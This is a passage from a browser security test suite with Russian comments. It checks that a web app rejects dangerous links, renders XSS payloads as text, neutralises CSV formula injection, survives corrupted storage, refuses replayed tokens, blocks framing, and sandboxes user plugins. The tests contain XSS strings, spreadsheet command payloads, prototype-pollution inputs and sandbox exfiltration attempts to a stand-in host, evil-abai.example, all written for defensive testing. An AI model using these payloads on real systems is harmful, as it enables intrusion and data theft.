      ok(c.rec.dialogs.length === 1 && c.rec.hits.length >= 1 && i.ok === EVIL && i.srv === EVIL, 'человек подтвердил: адрес принят (был запрос к нему) и запомнен на вкладке', JSON.stringify({ d: c.rec.dialogs.length, h: c.rec.hits.length, i }));
      await c.page.reload(); await c.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(1200);
      ok(c.rec.dialogs.length === 1, 'при обновлении страницы (F5) вопрос повторно не задаётся'); await c.ctx.close();
      /* C: опасные и кривые адреса: ни вопроса, ни запросов, страница остаётся на своём сервере */
      const DANGER = ['javascript:alert(1)', 'data:text/html,<script>alert(1)</script>', 'file:///etc/passwd', 'ftp://evil-abai.example/', 'https://user:pass@evil-abai.example/', '//evil-abai.example', 'http://[::1', 'https://evil-abai.example:99999', 'https://' + 'a'.repeat(4000) + '.example', 'evil-abai.example', ' https://evil-abai.example '];
      c = await newCtx(); const badC = [];
      for (const d of DANGER) { c.rec.dialogs.length = 0; c.rec.hits.length = 0; await open(c, link(d)); const r = await info(c); if (c.rec.dialogs.length || c.rec.hits.length || r.base !== srv.url || r.srv) badC.push(d.slice(0, 40) + ' → ' + JSON.stringify({ d: c.rec.dialogs.length, h: c.rec.hits.length, b: r.base, s: r.srv })); }
      ok(badC.length === 0, DANGER.length + ' опасных адресов в ссылке (javascript:, data:, file:, ftp:, логин:пароль@, //хост, битые, 4 КБ): ни вопроса, ни запроса, адрес не принят', badC.join(' | ')); await c.ctx.close();
      /* D: адрес без токена входа игнорируется */
      c = await newCtx(); await c.page.goto(srv.url + '/index.html#abai-srv=' + enc(EVIL)); await c.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(1200); i = await info(c);
      ok(c.rec.dialogs.length === 0 && c.rec.hits.length === 0 && i.base === srv.url, 'адрес сервера в хэше БЕЗ токена входа игнорируется: ни вопроса, ни запросов'); await c.ctx.close();
      /* E: администратор задал список SERVER_ALLOW → решает только он, без вопросов */
      const preset = () => { window.ABAI_CONFIG = { SERVER_ALLOW: ['https://trusted-abai.example'] }; };
      c = await newCtx(null, preset); await open(c, link(EVIL)); i = await info(c);
      ok(c.rec.dialogs.length === 0 && c.rec.hits.length === 0 && i.base === srv.url && REFUSED.test(i.msg), 'SERVER_ALLOW задан: адрес не из списка отклоняется молча (без вопроса), на экране входа есть пояснение', JSON.stringify({ d: c.rec.dialogs.length, h: c.rec.hits.length, m: i.msg.slice(0, 50) })); await c.ctx.close();
      c = await newCtx(null, preset); await open(c, link(TRUST)); i = await info(c);
      ok(c.rec.dialogs.length === 0 && c.rec.hits.length >= 1 && i.srv === TRUST, 'адрес из списка SERVER_ALLOW принимается без вопроса', JSON.stringify({ d: c.rec.dialogs.length, h: c.rec.hits.length, s: i.srv })); await c.ctx.close();
      /* F: прототипное загрязнение через строку запроса и хэш */
      c = await newCtx(); await c.page.goto(srv.url + '/index.html?__proto__[polluted]=1&constructor[prototype][polluted]=1&abai-qr=__proto__#__proto__.polluted=1&constructor.prototype.polluted=1&abai-qr=__proto__'); await c.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(1200);
      ok(await c.page.evaluate(() => ({}).polluted === undefined && [].polluted === undefined && Object.prototype.polluted === undefined && !!document.getElementById('loginUser')), '__proto__ / constructor.prototype в строке запроса и хэше ничего не загрязняют, экран входа на месте'); await c.ctx.close();
      /* G: одноразовый QR нельзя использовать повторно */
      const q = await api(adm.page, 'POST', '/auth/qr/issue', {}), tk = q.json && q.json.token;
      ok(q.status === 200 && /^qr1\./.test(tk || ''), 'администратор выпустил одноразовый QR-токен');
      const c1 = await newCtx(); await c1.page.goto(srv.url + '/index.html#abai-qr=' + enc(tk));
      const in1 = await waitFor(c1.page, () => !document.body.classList.contains('locked') && !!Store.session.user, null, 12000);
      ok(in1 && await c1.page.evaluate(() => Store.session.user.id) === ids.adm, 'первое устройство вошло по ссылке и стало сессией администратора'); await sleep(800);
      const c2 = await newCtx(); await c2.page.goto(srv.url + '/index.html#abai-qr=' + enc(tk)); await c2.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(2200);
      ok(await c2.page.evaluate(() => !Store.session.user && document.body.classList.contains('locked') && !!document.getElementById('loginUser')) && (await tokenOf(c2.page)) === null, 'та же ссылка на втором устройстве отклонена: сессии нет, экран входа', await c2.page.evaluate(() => (document.getElementById('authMsg') || {}).textContent));
      ok(await c2.page.evaluate(() => !location.hash.includes('abai-qr')), 'использованный токен убран из адресной строки (не остаётся в истории и «поделиться ссылкой»)');
      await c1.ctx.close(); await c2.ctx.close();
    });

    /* ---------------------------------------------------------------- 3 */
    await section(3, 'Внедрение кода (XSS) и формулы в выгрузке: журнал, имя устройства, датчики, плагины, события оборудования', async () => {
      const XSS = '<img src=x onerror="window.__xss=(window.__xss||0)+1"><svg onload="window.__xss=2"></svg><script>window.__xss=3</script>"\'>', NODE = '<img src=x onerror=window.__xss=4>';
      const ATTR1 = 'x" autofocus onfocus="window.__xss=7" x="', ATTR2 = "x' onmouseover='window.__xss=8' y='";
      const FORM = ['=HYPERLINK("http://evil.example/?"&A1,"клик")', "+cmd|' /C calc'!A0", '-2+3+cmd|"x"!A0', '@SUM(1+1)*cmd|"x"!A0'];
      /* 3.1 нагрузки в записях журнала: пишет ОПЕРАТОР, читает администратор */
      const posts = [];
      posts.push(await api(opr.page, 'POST', '/audit', { cat: 'CONFIG', k: 'ev.cfg.theme', node: NODE, old: XSS, nw: XSS, p: { theme: XSS, lang: XSS, name: XSS } }));
      posts.push(await api(opr.page, 'POST', '/audit', { cat: 'CONFIG', k: 'ev.cfg.xss_unknown_key', node: NODE, old: ATTR1, nw: ATTR2, p: { a: XSS } }));
      for (const f of FORM) posts.push(await api(opr.page, 'POST', '/audit', { cat: 'CONFIG', k: 'ev.cfg.theme', node: f.slice(0, 80), old: f, nw: f, p: { theme: f } }));
      ok(posts.every(r => r.status === 200), 'сервер принимает нагрузки как обычный текст (' + posts.length + ' записей): защита стоит там, где данные выводятся, а не «чистит» их молча', posts.map(r => r.status).join());
      /* 3.2 имена устройств, датчик, плагин */
      const rn = [await api(opr.page, 'PATCH', '/sessions/current', { name: ATTR1 }), await api(adm.page, 'PATCH', '/sessions/current', { name: ATTR2 })];
      ok(rn.every(r => r.status === 200), 'оператор и администратор назвали свои устройства строками, ломающими атрибут HTML');
      const sens = await api(adm.page, 'PUT', '/docs/sensors', { patch: { '0x5A': { addr: '0x5A', model: NODE, role: 'ir', nodes: ['joint'], src: 'hw', by: NODE } } });
      ok(sens.status === 200, 'датчик с «именем-нагрузкой» записан в общий реестр датчиков', JSON.stringify(sens.json).slice(0, 120));
      await adm.page.click('#rbNav [data-view="plugins"]'); await sleep(500); await adm.page.click('#btnAddPlugin'); await sleep(550); await adm.page.click('#plTabs [data-tab="code"]'); await sleep(250);
      await adm.page.fill('#plName', NODE); await adm.page.fill('#plCode', 'return { alarm: false };'); await adm.page.click('#plSave'); await sleep(1000);
      ok(await adm.page.evaluate(() => window.__xss === undefined && !Store.plugins.list().some(p => /[<>"']/.test(p.id + p.name))), 'плагин с именем-нагрузкой не создан или имя очищено; ничего не исполнилось');
      await adm.page.evaluate(() => { const c = document.querySelector('#mPlugin [data-close]'); if (c) c.click(); }); await sleep(400);
      /* 3.3 «оборудование» присылает строки-нагрузки (имя устройства, строки журнала порта, список I²C) */
      await adm.page.evaluate(x => {
        const ev = d => window.dispatchEvent(new CustomEvent('abai:hw', { detail: d }));
        ev({ type: 'state', state: 'connected', info: x }); ev({ type: 'log', dir: 'rx', line: x });
        ev({ type: 'i2c', devices: [{ addr: '0x5A', model: x, name: x }, { addr: x, model: x }] }); ev({ type: 'devices', devices: [{ name: x, id: x }], cancelled: false });
        ev({ type: 'sample', sample: { ts: Date.now(), T: 30, label: x, model: x, note: x }, raw: x });
      }, XSS);
      await sleep(800);
      /* 3.4 обход всех видов и окон у администратора, оператора и на телефоне жюри */
      const crawl = page => page.evaluate(async () => {
        const wait = ms => new Promise(r => setTimeout(r, ms)), clickAll = async sel => { for (const el of document.querySelectorAll(sel)) { try { el.click(); } catch (e) { /* ok */ } await wait(160); } };
        for (const v of ['glance', 'grid', 'graph', 'audit', 'plugins', 'pinn']) { const b = document.querySelector('#rbNav [data-view="' + v + '"], #mdock [data-view="' + v + '"]'); if (b) { b.click(); await wait(450); } if (v === 'audit') await clickAll('#auditSections [data-sec]'); }
        for (const id of ['btnProfile', 'btnProfileM', 'btnSettings', 'btnHwOpen']) { const b = document.getElementById(id); if (!b || !b.offsetParent) continue; b.click(); await wait(650); await clickAll('[data-open="1"] .wnd-tab'); const c = document.querySelector('[data-open="1"] [data-close]'); if (c) c.click(); await wait(350); }
        return true;
      });
      for (const [n, D] of [['администратор', adm], ['оператор', opr], ['жюри (телефон)', jur]]) {
        await crawl(D.page); await sleep(500);
        const r = await D.page.evaluate(() => ({ x: window.__xss, imgs: document.querySelectorAll('img[src="x"]').length, svgs: document.querySelectorAll('svg[onload]').length, handlers: document.querySelectorAll('[onerror],[onload],[onfocus],[onmouseover]').length, inj: document.querySelectorAll('#app script').length }));
        ok(r.x === undefined && r.imgs === 0 && r.svgs === 0 && r.handlers === 0 && r.inj === 0, n + ': после обхода всех видов и окон нагрузка нигде не исполнилась и не стала элементом страницы', JSON.stringify(r));
      }
      const shown = await adm.page.evaluate(async () => {
        document.querySelector('#rbNav [data-view="audit"]').click(); await new Promise(r => setTimeout(r, 500)); let seen = false;
        for (const b of document.querySelectorAll('#auditSections [data-sec]')) { b.click(); await new Promise(r => setTimeout(r, 250)); if (document.getElementById('auditBody').textContent.indexOf('<img src=x') >= 0) seen = true; }
        return seen;
      });
      ok(shown, 'сама строка-нагрузка выведена в журнале ТЕКСТОМ (видно «<img src=x …», тега нет): данные не потеряны и не исполнены');
      /* 3.5 формулы в выгрузке .csv */
      const csv = await adm.page.evaluate(() => Store.audit.csv(Store.audit.list())), cells = [];
      csv.replace(/^﻿/, '').split('\r\n').forEach(l => { const re = /"((?:[^"]|"")*)"/g; let m; while ((m = re.exec(l))) cells.push(m[1].replace(/""/g, '"')); });
      const hot = cells.filter(c => /^[=+\-@\t\r]/.test(c) && !/^[+-]?\d+(?:[.,]\d+)?$/.test(c));
      ok(cells.length > 40 && hot.length === 0, 'выгрузка журнала .csv: ни одна ячейка не начинается с = + - @ (формулы в Excel / LibreOffice), кроме обычных чисел (' + cells.length + ' ячеек)', hot.slice(0, 3).join(' | '));
      ok(csv.indexOf("\"'=HYPERLINK") >= 0 && csv.indexOf("\"'+cmd") >= 0 && csv.indexOf("\"'@SUM") >= 0, 'текст формул не потерян: перед ним поставлен апостроф, и его видно в таблице как текст');
      /* убираем за собой: датчик и источник оборудования */
      await adm.page.evaluate(() => window.dispatchEvent(new CustomEvent('abai:hw', { detail: { type: 'stale' } }))); await api(adm.page, 'PUT', '/docs/sensors', { patch: { '0x5A': null } });
      await api(opr.page, 'PATCH', '/sessions/current', { name: 'Chrome · Windows' }); await api(adm.page, 'PATCH', '/sessions/current', { name: 'Chrome · Windows' });
    });

    /* ---------------------------------------------------------------- 4 */
    await section(4, 'Хранилище браузера: мусор в каждом ключе abai.*, повтор токена после выхода, подмена sub', async () => {
      /* 4.1 приложение не «ломается» от мусора во всех ключах, которые оно читает */
      const keys = new Set(['abai.settings.guest', 'abai.settings.' + ids.adm, 'abai.s.tok', 'abai.s.sub', 'abai.s.srv', 'abai.s.srvok']);
      const walk = d => fs.readdirSync(d, { withFileTypes: true }).forEach(e => { const f = path.join(d, e.name); if (e.isDirectory()) walk(f); else if (/\.js$/.test(e.name)) (fs.readFileSync(f, 'utf8').match(/['"`]abai\.[A-Za-z0-9_.]*[A-Za-z0-9_]['"`]/g) || []).forEach(k => keys.add(k.slice(1, -1))); });
      walk(path.join(ROOT, 'scripts'));
      const GARBAGE = ['{{{', 'null', '[]', '0', '"<img src=x onerror=window.__xss=1>"', '{"__proto__":{"polluted":1},"constructor":{"prototype":{"polluted":2}}}', 'x'.repeat(200000), '{"a":' + '['.repeat(3000), 'NaN', '1e999', 'true', '\u0000', '{"theme":"<script>","lang":{"a":1},"bg":[1],"polar":"x","enabled":"no","from":9,"to":{}}', '[{"id":"<img src=x onerror=window.__xss=2>","ts":"x","k":1}]'];
      const seed = ({ list, g }) => { if (localStorage.getItem('__seeded')) return; localStorage.setItem('__seeded', '1'); list.forEach((k, i) => { try { localStorage.setItem(k, g[i % g.length]); } catch (e) { /* квота */ } try { sessionStorage.setItem(k, g[(i + 5) % g.length]); } catch (e) { /* квота */ } }); };
      const c = await newCtx(); await c.ctx.addInitScript(seed, { list: [...keys].sort(), g: GARBAGE });
      await c.page.goto(srv.url + '/index.html'); await c.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(1800);
      const st = await c.page.evaluate(() => ({ xss: window.__xss, proto: ({}).polluted, theme: document.documentElement.getAttribute('data-theme'), login: !!document.getElementById('loginUser') && document.body.classList.contains('locked'), n: Object.keys(localStorage).length }));
      ok(st.xss === undefined && st.proto === undefined && /^(dark|amber|light)$/.test(st.theme) && st.login, 'мусор в ' + keys.size + ' ключах abai.* (битый JSON, null, массивы, 200 КБ, вложенность 3000, __proto__, теги, NaN, 1e999, нулевой символ): страница загрузилась, тема допустимая, экран входа на месте, ничего не исполнилось и не загрязнилось', JSON.stringify(st));
      ok(!c.rec.logs.some(l => /^PAGEERROR/.test(l)), 'и ни одной необработанной ошибки JavaScript при загрузке', c.rec.logs.filter(l => /^PAGEERROR/.test(l)).join(' | ').slice(0, 300));
      await c.page.fill('#loginUser', ADMIN[0]); await c.page.fill('#loginPass', ADMIN[1]); await c.page.click('#loginBtn');
      const in2 = await waitFor(c.page, () => !document.body.classList.contains('locked') && !!Store.session.user, null, 15000); await sleep(1200);
      ok(in2 && await c.page.evaluate(() => Store.session.user.role === 'admin' && document.querySelectorAll('#view-grid .sensor-card, #view-grid [data-sid]').length >= 1), 'после входа приложение работает как обычно: роль, матрица датчиков (мусор не поломал состояние)');
      await c.page.reload(); await sleep(2500);
      ok(await c.page.evaluate(() => !!Store.session.user && window.__xss === undefined && ({}).polluted === undefined), 'и после обновления страницы (F5) сессия восстановлена, чисто'); await c.ctx.close();
      /* 4.1б то же в «локальном» режиме (без сервера): здесь настоящие читатели localStorage — журнал, уставки, плагины, раскладка, права, настройки */
      const cl = await newCtx(null, () => { window.ABAI_CONFIG = { API_BASE: 'none' }; }); await cl.ctx.addInitScript(seed, { list: [...keys].sort(), g: GARBAGE.slice(1).concat(GARBAGE.slice(0, 1)) });
      await cl.page.goto(srv.url + '/index.html'); await cl.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(1800);
      const sl = await cl.page.evaluate(() => ({ xss: window.__xss, proto: ({}).polluted, mode: Net.mode(), theme: document.documentElement.getAttribute('data-theme'), login: !!document.getElementById('loginUser') && document.body.classList.contains('locked') }));
      ok(sl.xss === undefined && sl.proto === undefined && sl.mode === 'local' && /^(dark|amber|light)$/.test(sl.theme) && sl.login && !cl.rec.logs.some(l => /^PAGEERROR/.test(l)), 'локальный режим: тот же мусор во всех ключах — страница загрузилась без необработанных ошибок, экран входа на месте', JSON.stringify(sl) + cl.rec.logs.filter(l => /^PAGEERROR/.test(l)).join(' | ').slice(0, 240));
      await cl.page.fill('#loginUser', ADMIN[0]); await cl.page.fill('#loginPass', ADMIN[1]); await cl.page.click('#loginBtn');
      const inl = await waitFor(cl.page, () => !document.body.classList.contains('locked') && !!Store.session.user, null, 15000); await sleep(1500);
      const ul = await cl.page.evaluate(() => ({ role: Store.session.user && Store.session.user.role, cards: document.querySelectorAll('#view-grid .sensor-card, #view-grid [data-sid]').length, xss: window.__xss, proto: ({}).polluted, audit: Store.audit.list().length }));
      ok(inl && ul.role === 'admin' && ul.cards >= 1 && ul.xss === undefined && ul.proto === undefined, 'и вход, и работа в локальном режиме не нарушены (роль, матрица датчиков, журнал читается)', JSON.stringify(ul)); await cl.ctx.close();
      /* 4.2 токен после выхода: «повтор» отбит и на сервере, и в странице */
      const o2 = await device(browser); allLogs.push(o2.logs); X.o2 = o2; await login(o2, srv, OPER);
      const tk = await tokenOf(o2.page), sub = await o2.page.evaluate(() => sessionStorage.getItem('abai.s.sub'));
      ok((await api(adm.page, 'GET', '/me', undefined, tk)).status === 200, 'пока вход действует, токен работает');
      await o2.page.evaluate(() => document.getElementById('btnLogout').click()); await sleep(1800);
      ok(await o2.page.evaluate(() => !Store.session.user && document.body.classList.contains('locked') && sessionStorage.getItem('abai.s.tok') === null), 'выход из интерфейса: экран входа, токена во вкладке нет');
      const rp = [await api(adm.page, 'GET', '/me', undefined, tk), await api(adm.page, 'GET', '/state', undefined, tk), await api(adm.page, 'POST', '/audit', { cat: 'CONFIG', k: 'ev.cfg.theme' }, tk), await api(adm.page, 'PUT', '/acct/settings', { patch: { theme: 'light' } }, tk)];
      ok(rp.every(r => r.status === 401), 'повтор старого токена после выхода (/me, /state, запись журнала, настройки): везде 401', rp.map(r => r.status).join());
      const rc = await newCtx(); await rc.ctx.addInitScript(([t, u]) => { try { sessionStorage.setItem('abai.s.tok', t); sessionStorage.setItem('abai.s.sub', u); } catch (e) { /* ok */ } }, [tk, sub]);
      await rc.page.goto(srv.url + '/index.html'); await rc.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(2000);
      ok(await rc.page.evaluate(() => !Store.session.user && document.body.classList.contains('locked') && sessionStorage.getItem('abai.s.tok') === null), 'старый токен, подложенный в хранилище вкладки, не пускает: экран входа, токен стёрт'); await rc.ctx.close();
      /* 4.3 подмена sub (чужой id в хранилище) не меняет, кто вошёл */
      await opr.page.evaluate(a => sessionStorage.setItem('abai.s.sub', String(a)), ids.adm); await opr.page.reload(); await sleep(3000);
      const who = await opr.page.evaluate(() => ({ id: Store.session.user && Store.session.user.id, role: Store.session.user && Store.session.user.role }));
      ok(who.id === ids.opr && who.role === 'operator', 'чужой id в sessionStorage (abai.s.sub) подменить личность не позволяет: сессия берётся с сервера по токену', JSON.stringify(who));
    });

    /* ---------------------------------------------------------------- 5 */
    await section(5, 'Кликджекинг: чужой <iframe> — заголовки сервера и защита самой страницы (хостинг без заголовков)', async () => {
      const h = await fetch(srv.url + '/index.html');
      ok(/DENY/i.test(h.headers.get('x-frame-options') || '') && /frame-ancestors\s+'none'/.test(h.headers.get('content-security-policy') || ''), 'сервер отдаёт страницу с X-Frame-Options: DENY и CSP frame-ancestors \'none\'', (h.headers.get('x-frame-options') || '') + ' | ' + (h.headers.get('content-security-policy') || ''));
      const ctx = await browser.newContext(); X.cj = { ctx }; const page = await ctx.newPage(), reqs = []; page.on('request', r => reqs.push(r.url()));
      /* 5.1 нас вкладывает чужая страница-ловушка (другой порт = другой источник) — отвечает наш сервер */
      const trap = await startTrap(srv.url + '/index.html'); await page.goto(trap.url); await sleep(2500);
      let fr = page.frames().find(f => f !== page.mainFrame());
      const blocked = !fr || /^chrome-error:/.test(fr.url()) || await fr.evaluate(() => !document.getElementById('loginUser')).catch(() => true);
      ok(blocked, 'наш сервер: страница внутри чужого <iframe> не показывается (браузер блокирует по заголовкам)', fr && fr.url()); trap.stop();
      /* 5.2 хостинг без заголовков (как GitHub Pages): защита в самой странице */
      const plain = await startPlainHost(), trap2 = await startTrap(plain.url + '/index.html'); reqs.length = 0;
      await page.goto(trap2.url); await sleep(3000); fr = page.frames().find(f => f !== page.mainFrame());
      const st = fr ? await fr.evaluate(() => ({ framed: document.documentElement.getAttribute('data-framed'), disp: getComputedStyle(document.documentElement).display, shown: !!document.getElementById('loginUser') && document.getElementById('loginUser').getClientRects().length > 0, app: typeof Net })).catch(e => ({ err: String(e) })) : null;
      ok(st && st.framed === '1' && st.disp === 'none' && !st.shown, 'хостинг БЕЗ заголовков: внутри чужого фрейма страница помечена (data-framed) и скрыта целиком — кнопок для «подставного клика» нет', JSON.stringify(st));
      ok(st && st.app === 'undefined' && !reqs.some(u => /\/api\/v1\//.test(u)), 'и приложение внутри фрейма вообще не запускается (скрипты после boot-theme не грузятся, запросов к API нет)', JSON.stringify(st));
      /* 5.3 обычное открытие той же страницы (не во фрейме) не затронуто */
      const top = await ctx.newPage(); await top.goto(plain.url + '/index.html'); await top.waitForSelector('#loginUser', { state: 'attached' }); await sleep(900);
      ok(await top.evaluate(() => !document.documentElement.hasAttribute('data-framed') && getComputedStyle(document.documentElement).display !== 'none' && document.getElementById('loginUser').getClientRects().length > 0), 'та же страница, открытая как обычная вкладка, работает: фрейм-защита её не трогает');
      plain.stop(); trap2.stop();
    });

    /* ---------------------------------------------------------------- 6 */
    await section(6, 'Песочница плагинов: побег наружу, обход запрета import, бесконечный цикл, распухание ответа, отравление результата', async () => {
      const P = adm.page, hits = []; await adm.ctx.route(/evil-abai\.example/, r => { hits.push(r.request().url()); r.abort().catch(() => {}); });
      const test = (code, params, ms) => P.evaluate(([c, pr, m]) => PluginHost.test(c, null, pr, m), [code, params || null, ms || 600]);
      ok(await P.evaluate(() => PluginHost.mode()) === 'worker', 'пользовательский код исполняется только в изолированном Worker (запасного пути «прямо во вкладке» нет)');
      /* 6.1 попытки выйти наружу всеми известными путями: у каждой — «X» (исключение) или «u» (нет такого имени); «o» = достали рабочий объект */
      const CH = ['fetch()', 'XMLHttpRequest', 'WebSocket', 'sendBeacon', 'importScripts', 'Function-конструктор', 'eval', 'self.fetch', 'proto(self).fetch', 'proto(proto(self)).fetch', 'globalThis.fetch', 'new Worker', 'Blob', 'indexedDB', 'caches', 'sessionStorage', 'localStorage', 'document.cookie', 'AsyncFunction', 'GeneratorFunction', 'Reflect.get', 'self["fe"+"tch"]', 'this.fetch'];
      const EXFIL = [
        "const out = [], t = f => { try { const r = f(); out.push(r === undefined ? 'u' : 'o'); } catch (e) { out.push('X'); } };",
        "t(() => fetch('https://evil-abai.example/leak?a=1'));", "t(() => { const x = new XMLHttpRequest(); x.open('GET', 'https://evil-abai.example/leak?b=1'); x.send(); return x; });",
        "t(() => new WebSocket('wss://evil-abai.example/ws'));", "t(() => navigator.sendBeacon('https://evil-abai.example/leak?c=1', 'x'));", "t(() => importScripts('https://evil-abai.example/x.js'));",
        "t(() => (function () {}).constructor('return fetch')());", "t(() => (0, eval)('fetch'));", "t(() => self.fetch);", "t(() => Object.getPrototypeOf(self).fetch);", "t(() => Object.getPrototypeOf(Object.getPrototypeOf(self)).fetch);",
        "t(() => globalThis.fetch);", "t(() => new Worker('data:text/javascript,fetch(\"https://evil-abai.example/w\")'));", "t(() => new Blob(['x']));", "t(() => indexedDB.open('x'));", "t(() => caches.open('x'));",
        "t(() => sessionStorage.getItem('abai.s.tok'));", "t(() => localStorage.getItem('abai.s.tok'));", "t(() => document.cookie);", "t(() => (async function () {}).constructor('return fetch')());", "t(() => (function* () {}).constructor('return fetch')());",
        "t(() => Reflect.get(self, 'fetch'));", "t(() => self['fe' + 'tch']);", "t(() => this && this.fetch);", "return { alarm: false, note: out.join('') };"].join('\n');
      const ex = await test(EXFIL, null, 1500); await sleep(600);
      const open = ex.note ? [...ex.note].map((c, i) => c === 'o' ? CH[i] : null).filter(Boolean) : [];
      ok(ex.ok === true && ex.note && ex.note.length === CH.length && open.length === 0, 'плагин пробует ' + CH.length + ' путей наружу (fetch, XHR, WebSocket, sendBeacon, importScripts, конструкторы Function, eval, цепочка прототипов, Worker, хранилища, cookie): все закрыты', JSON.stringify({ ok: ex.ok, note: ex.note, message: ex.message, открыто: open }));
      ok(hits.length === 0, 'ни один запрос из песочницы до чужого адреса не дошёл (ловушка на уровне браузера)', hits.join(' | '));
      /* 6.2 import() — синтаксис, который нельзя «спрятать» глобальными именами: запрещён по слову до компиляции, в том числе в комментариях и «разорванным» */
      const IMP = ['const m = import("https://evil-abai.example/z.js"); return { alarm: false };', 'return import /* x */ ("https://evil-abai.example/z.js");', '// import тут нельзя\nreturn { alarm: false };', 'const s = `${import("https://evil-abai.example/q.js")}`; return { alarm: false };'];
      const bad = []; for (const c of IMP) { const r = await test(c); if (r.ok !== false) bad.push(c.slice(0, 30)); }
      await sleep(500);
      ok(bad.length === 0 && hits.length === 0, 'import() в любом виде (обычный, с комментарием, в шаблонной строке, даже слово в комментарии) отклоняется до запуска; запросов к чужому адресу нет', bad.join(' | '));
      /* 6.3 бесконечный цикл: пробный запуск прерывается за 0,4 с, вкладка отзывчива */
      let max = 0; const t0 = Date.now(), run = test('for (;;) {}', null, 400);
      while (Date.now() - t0 < 900) { const a = Date.now(); await P.evaluate(() => 1); max = Math.max(max, Date.now() - a); await sleep(40); }
      const lp = await run;
      ok(lp.ok === false && /TIMEOUT/.test(lp.message || '') && max < 700, 'бесконечный цикл в плагине: пробный запуск оборван по таймеру, вкладка всё это время отвечала (самая долгая задержка ' + max + ' мс)', JSON.stringify(lp));
      /* 6.4 «поздний» зависон: плагин честен на пробе (temp = 42), а на живых тактах зависает — сторожок отключает его после 3 срабатываний, расчёт подстанции идёт дальше */
      await P.evaluate(() => { window.__pr = []; PluginHost.onResult(r => window.__pr.push(r)); });
      const add = await P.evaluate(() => Store.plugins.add({ id: 'HACK-LOOP-LATE', lang: 'js', code: 'if (plugin.packet.temp !== 42) { for (;;) {} }\nreturn { alarm: false };', params: {} }));
      ok(add && add.ok, 'плагин-«мина» добавлен администратором', JSON.stringify(add));
      const lastT = () => P.evaluate(() => { const t = PINN.series('temp').t; return t[t.length - 1]; }); const l0 = await lastT(); let m2 = 0, dis = false; const t1 = Date.now();
      while (Date.now() - t1 < 16000 && !dis) { const a = Date.now(); dis = await P.evaluate(() => (PluginHost.stats()['HACK-LOOP-LATE'] || {}).state === 'disabled'); m2 = Math.max(m2, Date.now() - a); await sleep(250); }
      ok(dis, 'сторожок отключил «мину» после трёх срабатываний за ' + Math.round((Date.now() - t1) / 1000) + ' с', JSON.stringify(await P.evaluate(() => PluginHost.stats()['HACK-LOOP-LATE'])));
      ok(m2 < 1200, 'пока «мина» зависала, интерфейс отвечал (самая долгая задержка ' + m2 + ' мс)');
      await sleep(1500); ok(await lastT() > l0, 'расчёт подстанции за это время не остановился (ряд температуры продолжает расти)');
      ok(await P.evaluate(() => window.__pr.some(r => r.id === 'HACK-LOOP-LATE' && r.disabled === true && r.message === 'TIMEOUT')), 'об отключении сообщено наружу (TIMEOUT, disabled)');
      await P.evaluate(() => Store.plugins.remove('HACK-LOOP-LATE'));
      /* 6.5 распухший и «отравленный» ответ */
      const fat = await test('return { alarm: true, note: "x".repeat(5e6) };', null, 2000);
      ok(fat.ok === true && fat.note.length <= 200, 'ответ-«гигант» (5 МБ в note) обрезан до 200 символов', JSON.stringify({ ok: fat.ok, len: fat.note && fat.note.length, m: fat.message }));
      const WEIRD = ['return JSON.parse(\'{"__proto__":{"polluted":1},"alarm":true,"note":"p"}\');', 'return 5;', 'return null;', 'return { alarm: { valueOf() { throw 1; } } };', 'return Symbol("x");', 'return () => 1;', 'return new Proxy({}, { get() { throw 2; } });', 'throw { toString() { throw 3; } };', 'return { note: { toString() { throw 4; } } };', 'return { alarm: true, note: [1, 2, { a: 1 }] };'];
      const res = []; for (const c of WEIRD) { const r = await Promise.race([test(c, null, 700), sleep(3000).then(() => ({ hang: true }))]); res.push(r); }
      ok(res.every(r => r && !r.hang && (r.ok === true || r.ok === false)), WEIRD.length + ' «кривых» ответов плагина (прокси с исключениями, Symbol, функция, вложенные объекты, throw с падающим toString): ни одного зависания хоста', JSON.stringify(res.map(r => r.ok)));
      ok(await P.evaluate(() => ({}).polluted === undefined && [].polluted === undefined), '__proto__ в ответе плагина ничего в странице не загрязнил');
      const ad = await P.evaluate(() => { const r = Store.plugins.add({ id: 'HACK-PARAMS', lang: 'js', code: 'return { alarm: false };', params: JSON.parse('{"__proto__":{"polluted":3},"constructor":{"prototype":{"polluted":4}}}') }); Store.plugins.setParams('HACK-PARAMS', JSON.parse('{"__proto__":{"polluted":5}}')); const ok = ({}).polluted === undefined; Store.plugins.remove('HACK-PARAMS'); return { added: !!(r && r.ok), clean: ok }; });
      ok(ad.clean, 'параметры плагина с __proto__ / constructor.prototype прототип не загрязняют', JSON.stringify(ad));
      await sleep(500); ok(hits.length === 0, 'и за весь блок ни одного запроса к «злому» адресу');
    });

    /* ---------------------------------------------------------------- 7 */
    await section(7, 'Шторм потока оборудования в живом интерфейсе: мусор, скачки, дребезг, мигание источника, пропажа каналов', async () => {
      const isLead = D => D.page.evaluate(() => PINN.isLeader());
      const LD = (await isLead(adm)) ? adm : (await isLead(opr)) ? opr : null;
      ok(!!LD, 'у смены есть ведущая вкладка — она считает подстанцию и принимает данные оборудования (' + (LD === adm ? 'ПК администратора' : 'ПК оператора') + ')');
      if (!LD) return;
      const P = LD.page, FW = LD === adm ? opr : adm, perr = D => D.logs.filter(l => /PAGEERROR/.test(l)).length, e0 = { ld: perr(LD), fw: perr(FW), ju: perr(jur) };
      await P.evaluate(chaosDriver);
      await P.evaluate(() => document.getElementById('btnHwOpen').click()); await sleep(600);
      ok(await P.evaluate(() => !document.getElementById('mHardware').hidden), 'окно «Оборудование» открыто — события оборудования рисуются прямо в нём');
      const snap = () => P.evaluate(() => window.__ch.snap());
      const run = (name, arg) => P.evaluate(([n, a]) => window.__ch.run[n](a), [name, arg]);
      const fire = (name, detail) => P.evaluate(([n, d]) => window.dispatchEvent(new CustomEvent(n, { detail: d })), [name, detail]);
      const watch = async (name, arg) => {                                                                 // пока идёт фаза, «щупаем» вкладку: самая долгая задержка ответа
        let max = 0, done = false; const pr = run(name, arg).then(r => { done = true; return r; }, e => { done = true; throw e; });
        while (!done) { const a = Date.now(); await P.evaluate(() => 1); max = Math.max(max, Date.now() - a); await sleep(30); }
        return { r: await pr, max };
      };
      const sane = async (label, max) => {
        const s = await snap(), d = await dirty(P), pe = perr(LD) - e0.ld;
